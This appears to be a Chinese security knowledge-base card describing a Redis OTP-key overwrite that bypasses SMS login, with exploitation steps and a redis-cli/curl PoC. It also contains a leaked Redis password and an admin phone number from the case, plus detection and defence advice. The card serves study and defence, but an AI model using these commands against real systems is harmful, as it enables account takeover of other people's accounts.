---
id: web-generic-auth-redis-otp-key-overwrite-sms-login
title: Redis 短信验证码可被覆写：拿到 Redis 写权限后 SET 预测键值绕过短信登录
type: scenario
domain: web
path: web/generic/auth
technique: redis-otp-key-overwrite-sms-login-bypass
tags:
- web
- auth
- sms
- otp
- redis
- cache
- account-takeover
- config-leak
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1113
  verified_at: '2026-12-13T03:58:24+08:00'
  notes: 已对照原文全文并补读关键图（03/13/14/24/25/26/27/28-40等）：图03 application-sxj.yaml含redis host 127.0.0.1 port 6379 password Sxy000**；图13 AdminIndexConller登录代码用RedisConstant.ADMIN_PHONE_CODE+手机号取Redis值与用户输入直接比对；图24 sys_user表中13238424249为type=1管理员tw且state=0（按原文已启用）；图28/29/31/36/37/38/40为登录后的后台数据报表、账单统计、渠道/额度/费率管理页面（总还款订单量1857、服务费4051915等），佐证用SET ADMIN-PHONE13238424249 1234登录成功；图25/26为登录页、图27为数据库查询。已将confidence由medium升为high并更新PoC说明。卡片无比赛名/来源/URL，dedup返回空候选，人工比对sms-code/jeecgboot-captcha等卡均非同链
url: /docs/web/generic/auth/web-generic-auth-redis-otp-key-overwrite-sms-login/
draft: false
kb_aliases:
- Redis 验证码覆写
- SET ADMIN-PHONE 验证码
- 短信验证码存 Redis 键可预测
- 配置泄露 Redis 密码任意登录
- OTP 缓存越权写入
---

## 一句话结论

当应用把短信验证码以"固定前缀 + 手机号"的可预测键存进 Redis、登录校验只比对 Redis 里的值时，拿到 Redis 写权限的攻击者（本例从站点 jar 的 `application-sxj.yaml` 中取得 Redis 密码）可以直接 `SET ADMIN-PHONE<手机号> 1234` 并设置过期时间，再用该手机号与 `1234` 登录任意账号（本例为后台管理员），无需触发或接收真实短信。

## 原理

- **OTP 的存储方式**：发码接口生成验证码后写入 Redis，键由业务前缀与手机号拼接（如 `ADMIN-PHONE` + 手机号），并设置 TTL；登录接口用同样的键读取并比对。
- **键可预测**：键规则来自代码、前端或接口参数，攻击者可以离线推算出任意手机号对应的键，不必先调用发码接口。
- **校验的唯一依据是 Redis 值**：服务端没有把验证码与发码记录、会话、手机号绑定，也没有服务端签名或一次性消费校验；谁能写 Redis，谁就等价于掌握了验证码签发权。
- **写权限来源**：本例从应用 jar 内的 `application-sxj.yaml` 读取 `redis.host/port/password`（应用配置泄露）；其他常见来源包括 Redis 未授权访问、弱口令、SSRF 打通到 Redis、容器/镜像配置文件读取等。
- **为什么成立**：验证码校验本质是一次外部可变状态的读取；访问控制完全落在 Redis 凭据上，凭据泄露 + 可预测键 + 无发送记录校验，三者叠加即可任意登录。

## 触发条件

- 短信验证码存储在 Redis，且键可预测（固定前缀/手机号拼接）。
- 攻击者可写 Redis（凭据泄露、未授权、SSRF、内网可达等）。
- 登录接口接受"手机号 + 验证码"，且不校验是否刚刚发过码、无发码记录比对。
- 目标手机号对应的账号存在（如管理员账号）。

## 利用步骤

1. 从应用配置、镜像或 jar 包中提取 Redis 连接信息（host/port/password）与 OTP 键规则（代码、抓包或前端 JS）。
2. 连接 Redis：`redis-cli -h <host> -p <port> -a '<password>'`。
3. 写入目标键：`SET ADMIN-PHONE<受害手机号> 1234`，随后 `EXPIRE ADMIN-PHONE<受害手机号> 600`（按实际前缀/键名调整）。
4. 用受害手机号与 `1234` 调用登录接口，验证码比对通过，获得会话/后台权限。
5. 若后台还有二次短信校验，按同样方式覆写对应键；完成后可 `DEL` 键或等待过期（取证场景保留键值作为证据）。
6. 复盘键是否带角色前缀（ADMIN/USER），按角色选择正确键，避免写到用户侧键。

## PoC

```bash
redis-cli -h 127.0.0.1 -p 6379 -a '<redis_password>'
127.0.0.1:6379> SET ADMIN-PHONE13238424249 1234
OK
127.0.0.1:6379> EXPIRE ADMIN-PHONE13238424249 600
(integer) 1

# 登录接口使用同一手机号 + 验证码 1234
curl -s -X POST 'http://target/api/admin/login' \
     -d 'phone=13238424249&code=1234'
```

说明：键名与前缀需按目标代码/抓包确认；本例登录代码为 `RedisConstant.ADMIN_PHONE_CODE + 手机号` 取 Redis 值与用户输入直接比对。原文文字记录用该手机号+1234成功登录，其后展示的后台数据报表/账单/渠道/额度等管理页面（如总还款订单量1857、服务费4,051,915）均为登录后的后台界面，佐证该次短信验证码登录成功。

## 变体与关联

- **键规则变体**：`sms:code:<phone>`、`login:<phone>`、带角色/业务前缀或手机号哈希的键；以实际代码与抓包为准。
- **写权限来源变体**：配置文件/jar/镜像泄露 Redis 口令、Redis 未授权与弱口令、SSRF（gopher/HTTP）打通 Redis、容器内应用配置读取。
- 其他 OTP 绕过：`[[web-generic-auth-sms-code-multi-number-shared-arbitrary-login]]`（多号码共享同一验证码）、`[[mobile-android-sms-login-code-bruteforce-replay]]`（验证码可爆破/重放）、`[[web-generic-auth-sms-code-empty-field-arbitrary-register-login]]`（空验证码注册/登录）。
- 边界：键中含不可预测随机数并绑定 session、登录时校验发码记录/频控/一次性消费、Redis ACL 只允许应用读、验证码与手机号哈希绑定并有服务端签名时，本手法失效。

## 检测与防御

- **验证码设计**：OTP 键使用不可预测 token 并绑定手机号与会话，登录时校验发码记录、频控与一次性消费，不能只托付给可写缓存。
- **凭据管理**：不要把 Redis/数据库口令明文放进可下载的 jar/镜像/配置样例；Redis 使用 ACL 与最小权限、仅本地/内网监听、强口令并禁用危险命令。
- **检测**：Redis 中出现业务前缀键的 `SET` 而无对应发码日志；登录成功但无短信发送记录；同一手机号短时间内验证码变更；后台登录来源 IP/UA 异常。
- **响应**：轮换 Redis 与后台凭据、清理恶意键值、比对发码日志与登录日志的差异并审计相关账号。
